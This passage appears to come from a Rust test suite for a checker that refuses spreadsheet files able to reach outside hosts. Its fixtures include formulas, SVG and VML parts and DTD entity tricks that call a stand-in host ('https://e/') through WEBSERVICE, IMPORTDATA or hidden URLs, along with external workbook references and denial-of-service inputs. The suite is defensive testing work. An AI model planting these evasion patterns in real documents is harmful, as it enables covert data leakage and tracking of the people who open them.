            "<?xml version=\"1.0\"?><!DOCTYPE svg PUBLIC \"-//W3C//DTD SVG 1.1//EN\" \"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd\"><svg xmlns=\"http://www.w3.org/2000/svg\" version=\"1.1\"><style>/* https://a */ .on{fill:url(#g);font-family:'\\5FAE'}</style><g o=\"1\" class=\"a onb=c\"/><use href=\"#a\"/><text>on x = https://a</text><image href=\"data:image/png;base64,//AA\"/></svg>",
            false,
        ),
        // Parts nothing leads to.
        ("xl/richData/a.xml", "", web, true),
        (
            "xl/c.xml",
            "",
            "<connections><connection id=\"1\" name=\"W\"/></connections>",
            true,
        ),
        ("xl/q.xml", "", "<queryTable name=\"a\"/>", true),
        (
            "xl/e.xml",
            "",
            "<externalLink><externalBook/></externalLink>",
            true,
        ),
        ("xl/w.xml", "", "<we:webextension xmlns:we=\"w\"/>", true),
        ("customUI/a.xml", "", "<customUI onLoad=\"x\"/>", true),
        // Places in other files, though the relationship is said to stay here.
        (sheet, "", to_file.as_str(), true),
        (sheet, "", coded.as_str(), true),
        (sheet, "", bare.as_str(), true),
        (sheet, "", place.as_str(), false),
        (sheet, "", odd.as_str(), true),
        (sheet, "", known.as_str(), false),
    ] {
        let file = with_parts("<sheetData/>", &[(part, kind, text)]);
        let open = said_of(&file, CHANGE);
        let refused = edit(&file, CHANGE, &is_closed());
        if refused.is_err() != bad || open.len() > 1 {
            wrong.push(format!("{part} {text}: {open:?} {:?}", refused.err()));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n\n"));
}

/// What an independent review of the check above got past it, what it made
/// slow, and the ordinary workbooks it found refused.
#[test]
fn what_the_review_of_closed_found() {
    let cell =
        |f: &str| format!("<sheetData><row r=\"1\"><c r=\"A1\"><f>{f}</f></c></row></sheetData>");
    let name = |n: &str, f: &str| format!("<definedName name=\"{n}\">{f}</definedName>");
    let own = |n: &str, f: &str| {
        format!("<definedName name=\"{n}\" localSheetId=\"0\">{f}</definedName>")
    };
    let link = |to: &str| {
        format!("<sheetData/><hyperlinks><hyperlink ref=\"A1\" location=\"{to}\"/></hyperlinks>")
    };
    let dummy = |f: &str| cell(&format!("IFERROR(__xludf.DUMMYFUNCTION(\"{f}\"),1)"));
    let handed = |f: &str| cell(&format!("_xlfn.LET(_xlpm.q,{f},_xlpm.q(\"https://e/\"))"));
    let function = "_xlfn.LAMBDA(_xlpm.x,_xlpm.x+1)";
    let none = String::new;
    let mut wrong: Vec<String> = Vec::new();
    for (names, sheet, bad) in [
        (name("WEBSERVICE", "1"), handed("_xlfn.WEBSERVICE"), true),
        (name("IMAGE", "1"), handed("_xlfn.IMAGE"), true),
        (name("HYPERLINK", "1"), handed("_xlfn.HYPERLINK"), true),
        (name("IMPORTDATA", "1"), handed("IMPORTDATA"), true),
        (
            name("WEBSERVICE", "1"),
            cell("_xlfn.MAP(A2:A3,_xlfn.WEBSERVICE)"),
            true,
        ),
        (none(), handed("_xleta.IMPORTCSV"), true),
        (none(), cell("_xlfn.MAP(A2:A3,_xleta.PY)"), true),
        (
            none(),
            cell("\"it's\"&amp;_xlfn.MAP(A2:A3,_xlfn.NEWFETCH)"),
            true,
        ),
        (none(), cell("\"don't use _xlfn.FOO here\""), false),
        (none(), dummy("NEWIMPORT(\"\"https://e/\"\")"), true),
        (
            none(),
            dummy("ARRAYFORMULA(QUERY(A2:B;\"\"select A\"\";SPLIT(A1,\"\"f(\"\")))"),
            false,
        ),
        (
            none(),
            "<sheetData/><dataConsolidate><dataRefs><dataRef sheet=\"[\\\\e\\x.xlsx]S\"/></dataRefs></dataConsolidate>".into(),
            true,
        ),
        (
            none(),
            "<sheetData/><dataConsolidate><dataRefs><dataRef name=\"'\\\\e\\x.xlsx'!N\"/></dataRefs></dataConsolidate>".into(),
            true,
        ),
        (
            none(),
            cell("SUM(T['#])&amp;_xlfn.MAP(A2:A3,_xlfn.NEWFETCH)"),
            true,
        ),
        // Ordinary ones.
        (none(), dummy("LET(f,LAMBDA(x,x+1),f(2))"), false),
        (
            name("AI", "0.5"),
            cell("_xlfn.MAP(A2:A3,_xlfn.LAMBDA(_xlpm.x,_xlpm.x*AI))"),
            false,
        ),
        (none(), link("'Jan. 2024'!A1"), false),
        (none(), cell("_xlfn.ORG.LIBREOFFICE.REGEX(A2,\"a\")"), false),
        (none(), cell("_xlfn.ORG.OPENOFFICE.EASTERSUNDAY(2024)"), false),
        (none(), cell("_xlfn.ORG.LIBREOFFICE.NEWFETCH(A2)"), true),
        (none(), cell("_FV(A2,\"Price\")"), false),
        (name("N", "!$A$1"), cell("1"), false),
        (name("N", "SUM(!$A$1:$A$3)+!A1"), cell("1"), false),
        (name("N", "!WEBSERVICE(!A1)"), cell("1"), true),
        (none(), cell("Data!$A$1:#REF!"), false),
        (none(), cell("SUM(#REF!:#REF!)+#REF!#REF!"), false),
        (none(), cell("#FIELD!+1"), false),
        (own("NF", function), cell("Invoice!NF(2)"), false),
        (name("NF", function), cell("Data!NF(2)"), false),
        (own("NF", "1"), cell("Invoice!NF(2)"), true),
        (
            name("Curry", "_xlfn.LAMBDA(_xlpm.a,_xlfn.LAMBDA(_xlpm.b,_xlpm.a+_xlpm.b))")
                + &name("AddOne", "Curry(1)"),
            cell("AddOne(2)"),
            false,
        ),
        (
            name("F", function) + &name("G", "INDEX(_xlfn.VSTACK(F,F),1)"),
            cell("G(2)"),
            false,
        ),
    ] {
        let refused = edit(&template(&names, &sheet), CHANGE, &is_closed());
        if refused.is_err() != bad {
            wrong.push(format!("{names} {sheet}: {:?}", refused.err()));
        }
    }
    let all = said_of(&template("", &handed("_xleta.IMPORTCSV")), CHANGE);
    assert!(
        all.len() == 1 && all[0].message.contains("IMPORTCSV"),
        "{all:?}"
    );
    let main = "application/vnd.openxmlformats-officedocument.spreadsheetml";
    let cache = format!("{main}.pivotCacheDefinition+xml");
    let source = |a: &str| {
        format!(
            "<pivotCacheDefinition><cacheSource type=\"worksheet\"><worksheetSource ref=\"A1:B2\" {a}/></cacheSource></pivotCacheDefinition>"
        )
    };
    let svg = |inner: &str| format!("<svg>{inner}</svg>");
    let spaces = " ".repeat(2100);
    let page = relation("hyperlink", "https://e/a.png", true);
    let sheet = "xl/worksheets/_rels/sheet2.xml.rels";
    let media = "xl/media/i.svg";
    let vml = "application/vnd.openxmlformats-officedocument.vmlDrawing";
    let broken = "<xml><v:imagedata o:relid=\"r1\"/><br></xml>".to_owned();
    let drawing = "xl/drawings/v.bin";
    let link_of = "xl/drawings/_rels/v.bin.rels";
    let cases: Vec<(Vec<(&str, &str, String)>, bool)> = vec![
        (
            vec![(media, "", svg(&format!("<a fill=\"url({spaces}https://e/a)\"/>")))],
            true,
        ),
        (
            vec![(media, "", svg(&format!("<a style=\"b:image-set({spaces}'https://e/a' 1x)\"/>")))],
            true,
        ),
        (vec![(media, "", svg("<a style=\"b:image('https://e/a')\"/>"))], true),
        (vec![(media, "", svg("<meta content=\"0;url=https://e/\"/>"))], true),
        (vec![(media, "", svg("<animate attributeName=\"src\" to=\"https://e/\"/>"))], true),
        (
            vec![(drawing, vml, broken.clone()), (link_of, "", page.clone())],
            true,
        ),
        (vec![(drawing, "", broken), (link_of, "", page)], true),
        (
            vec![(
                "xl/richData/s.xml",
                "",
                "<rvStructures><s t=\"_linkedentity2\"/></rvStructures>".into(),
            )],
            true,
        ),
        (vec![("xl/p.xml", &cache, source("sheet=\"1.2 Old\""))], false),
        (vec![("xl/p.xml", &cache, source("name=\"Image\""))], false),
        (vec![("xl/p.xml", &cache, source("name=\"'x.xlsx'!N\""))], true),
        (vec![(sheet, "", relation("extendedProperties", "../a.xml", false))], false),
        (vec![(sheet, "", relation("hdphoto", "../a.wdp", false))], false),
        (
            vec![(
                media,
                "",
                "<!DOCTYPE svg PUBLIC \"-//W3C//DTD SVG 1.1//EN\" \"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd\" [<!ENTITY ns_svg \"http://www.w3.org/2000/svg\">]><svg xmlns=\"&ns_svg;\"/>".into(),
            )],
            false,
        ),
        (
            vec![(
                media,
                "",
                svg("<text>src=/home/x data=https://a</text><desc>Colour url(https://x)</desc><style>a{b:url(data:application/vnd.ms-fontobject;base64,AA)}</style>"),
            )],
            false,
        ),
    ];
    for (parts, bad) in cases {
        let more: Vec<(&str, &str, &str)> =
            parts.iter().map(|(n, k, t)| (*n, *k, t.as_str())).collect();
        let refused = edit(&with_parts("<sheetData/>", &more), CHANGE, &is_closed());
        if refused.is_err() != bad {
            let short: String = format!("{parts:?}").chars().take(300).collect();
            wrong.push(format!("{short}: {:?}", refused.err()));
        }
    }
    let long = "a".repeat(100);
    for text in [
        "<!DOCTYPE svg [<!ENTITY q \"'\">]><svg><image t='&q; x=\"' href='https://e/a.png' y='\"'/></svg>".to_owned(),
        format!("<!DOCTYPE svg [<!ENTITY {long} \"https:\">]><svg><image href=\"&{long};//e/a\"/></svg>"),
        "<!DOCTYPE svg [<!ATTLIST image href CDATA \"https://e/a.png\">]><svg><image/></svg>".into(),
        svg("<style><x></x>a{b:url(https://e/)}</style>"),
        svg("<button formaction=\"https://e/\"/>"),
        svg("<image imagesrcset=\"https://e/ 1x\"/>"),
        svg(&format!("<a style=\"b:url('data:{}image/svg+xml,x')\"/>", " ".repeat(200))),
        svg("<v:fill o:althref=\"https://e/a.png\"/>"),
        "<xml><v:fill o:althref=\"https://e/a.png\"/></xml>".into(),
    ] {
        let part = if text.starts_with("<xml>") { "xl/drawings/v.vml" } else { media };
        let file = with_parts("<sheetData/>", &[(part, "", &text)]);
        if edit(&file, CHANGE, &is_closed()).is_ok() {
            wrong.push(text);
        }
    }
    let mut latin: Vec<(String, Vec<u8>)> =
        unzip(&template("", "<sheetData/>")).into_iter().collect();
    let mut picture = b"<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><svg><title>".to_vec();
    picture.extend([0xe4, 0x80]);
    picture.extend(b"</title></svg>");
    latin.push((media.into(), picture));
    if let Err(e) = edit(&zip_of(&latin), CHANGE, &is_closed()) {
        wrong.push(format!("latin: {e:?}"));
    }
    // A sheet whose name has a sign that is written in two ways.
    let mut odd: Vec<(String, Vec<u8>)> =
        unzip(&template(&name("N", "'Da&#10;ta'!$A$1"), "<sheetData/>"))
            .into_iter()
            .collect();
    for (part, data) in &mut odd {
        if part == "xl/workbook.xml" {
            let text = String::from_utf8_lossy(data).into_owned();
            *data = text.replace("name=\"Data\"", "name=\"Da_x000a_ta\"").into();
        }
    }
    if let Err(e) = edit(&zip_of(&odd), CHANGE, &is_closed()) {
        let text = format!("{e:?}");
        if text.contains("the name \\\"N\\\"") {
            wrong.push(text);
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n\n"));
    // Work grows with the size of a part, not faster.
    let words = vec!["RUN"; 2000].join("+1+");
    let cells: String = (1..=40)
        .map(|r| format!("<row r=\"{r}\"><c r=\"A{r}\"><f>{words}</f></c></row>"))
        .collect();
    let start = Instant::now();
    let _ = edit(
        &template(
            &name("RUN", "1"),
            &format!("<sheetData>{cells}</sheetData>"),
        ),
        CHANGE,
        &is_closed(),
    );
    for (part, text) in [
        (media, svg(&format!("<a {}/>", "src=".repeat(100_000)))),
        (
            "xl/drawings/v.vml",
            format!("<a {}/>", "href=".repeat(100_000)),
        ),
        (media, format!("{}<svg/>", "<!doctype".repeat(50_000))),
        (media, svg(&"<a b=\"url(\"/>".repeat(50_000))),
        (
            media,
            format!(
                "<!DOCTYPE s [{}]><svg/>",
                "<!ENTITY a \"b\">".repeat(20_000)
            ),
        ),
        (
            media,
            format!(
                "<!DOCTYPE s [<!ENTITY a \"{}\">]><svg>{}</svg>",
                "b".repeat(200),
                "&a;".repeat(100_000)
            ),
        ),
    ] {
        let _ = edit(
            &with_parts("<sheetData/>", &[(part, "", &text)]),
            CHANGE,
            &is_closed(),
        );
    }
    assert!(
        start.elapsed() < Duration::from_secs(20),
        "{:?}",
        start.elapsed()
    );
}
